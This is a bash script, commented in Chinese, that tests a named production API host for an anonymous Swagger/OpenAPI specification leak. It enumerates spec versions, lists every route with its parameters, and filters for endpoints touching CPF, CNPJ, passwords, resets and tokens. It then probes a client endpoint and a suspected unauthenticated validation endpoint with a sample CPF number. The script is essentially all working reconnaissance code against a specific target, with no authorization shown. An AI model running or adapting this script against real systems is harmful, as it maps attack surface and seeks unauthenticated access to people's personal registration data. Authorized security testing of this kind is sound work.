#!/usr/bin/env bash
# 匿名 Swagger / OpenAPI 全量规范泄露验证 + 攻击面提取
# 用法: ./swagger_anon_openapi_leak.sh https://plataforma-cadastro.production.api.genial.systems
set -u
HOST="${1:?usage: $0 https://target-host}"
UA="sec-test"

echo "== 1) Swagger UI 是否匿名可达 =="
curl -sk --noproxy '*' -A "$UA" -o ui.html -w 'GET /swagger/index.html -> %{http_code} %{size_download}B\n' "$HOST/swagger/index.html"
grep -oiE '<title>[^<]*</title>' ui.html || echo "(no title found)"

echo
echo "== 2) 多版本规范枚举 =="
for v in v1 v2 v3 v4; do
  printf 'GET /swagger/%s/swagger.json -> ' "$v"
  code=$(curl -sk --noproxy '*' -A "$UA" -o "sw_$v.json" -w '%{http_code} %{size_download}' "$HOST/swagger/$v/swagger.json")
  echo "$code"
done

echo
echo "== 3) 规范统计（版本 / 标题 / paths 数量） =="
python3 - <<'PY'
import json,glob
for f in sorted(glob.glob("sw_v*.json")):
    try:
        d=json.load(open(f))
    except Exception as e:
        print(f, "not-json:", e); continue
    p=d.get("paths",{}) or {}
    print(f"{f}: spec={d.get('openapi') or d.get('swagger')} "
          f"title={d.get('info',{}).get('title')} paths={len(p)} "
          f"securitySchemes={list((d.get('components') or {}).get('securitySchemes',{}) or (d.get('securityDefinitions') or {}))}")
PY

echo
echo "== 4) 路由清单（方法 / 路径 / 参数 / summary） =="
python3 - <<'PY' > routes.txt
import json,os
f="sw_v1.json"
if not os.path.exists(f): raise SystemExit
d=json.load(open(f))
for path,ops in (d.get("paths") or {}).items():
    for m,op in ops.items():
        if not isinstance(op,dict): continue
        if m.lower() not in ("get","post","put","delete","patch"): continue
        params=[p.get("name") for p in op.get("parameters",[])]
        print(m.upper(), path, params, "#", op.get("summary",""))
PY
wc -l routes.txt 2>/dev/null || true
grep -iE 'cpf|cnpj|email|cliente|cadastro|valid|senha|reset|token|internal' routes.txt 2>/dev/null | head -50 || true

echo
echo "== 5) 对照组：业务接口是否仍要求登录 =="
curl -sk --noproxy '*' -A "$UA" -w '\n[%{http_code}]\n' "$HOST/api/v1/Cadastro/clientes"

echo
echo "== 6) 规范中点出的疑似零凭据端点 =="
curl -sk --noproxy '*' -A "$UA" -w '\n[%{http_code}]\n' "$HOST/api/v1/Cadastro/valida-dados?CPFCNPJ=52998224725"